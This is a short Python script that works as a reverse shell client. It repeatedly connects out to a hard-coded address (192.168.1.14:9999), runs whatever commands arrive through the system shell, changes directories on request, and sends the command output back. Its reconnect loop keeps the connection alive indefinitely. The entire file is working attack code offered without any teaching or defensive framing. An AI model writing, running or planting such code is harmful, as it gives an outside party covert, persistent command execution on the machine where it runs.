import socket
import os
import subprocess
import time

host = "192.168.1.14"
port = 9999


def connect():
    """Keep trying until we get a live socket back. Returns a fresh, connected socket."""
    while True:
        s = socket.socket()
        try:
            s.connect((host, port))
            return s
        except Exception:
            s.close()          # discard the dead socket before retrying
            time.sleep(5)      # wait before the next attempt (don't hammer the network / CPU)


def handle_session(s):
    """Serve commands on a connected socket until it drops."""
    while True:
        data = s.recv(1024)

        # Empty bytes = the server closed the connection. Bail out so we can reconnect.
        if not data:
            return

        if data[:2].decode("utf-8") == "cd":
            os.chdir(data[3:].decode("utf-8"))

        if len(data) > 0:
            cmd = subprocess.Popen(
                data[:].decode("utf-8"),
                shell=True,
                stdout=subprocess.PIPE,
                stdin=subprocess.PIPE,
                stderr=subprocess.PIPE,
            )
            output_byte = cmd.stdout.read() + cmd.stderr.read()
            output_str = str(output_byte, "utf-8", errors="replace")
            currentWD = os.getcwd() + ">"
            s.send(str.encode(output_str + currentWD))


# Outer loop: connect, serve, and reconnect forever.
while True:
    s = connect()
    try:
        handle_session(s)
    except Exception:
        pass                   # any socket error during the session -> fall through to reconnect
    finally:
        s.close()              # always clean up before looping back to connect()
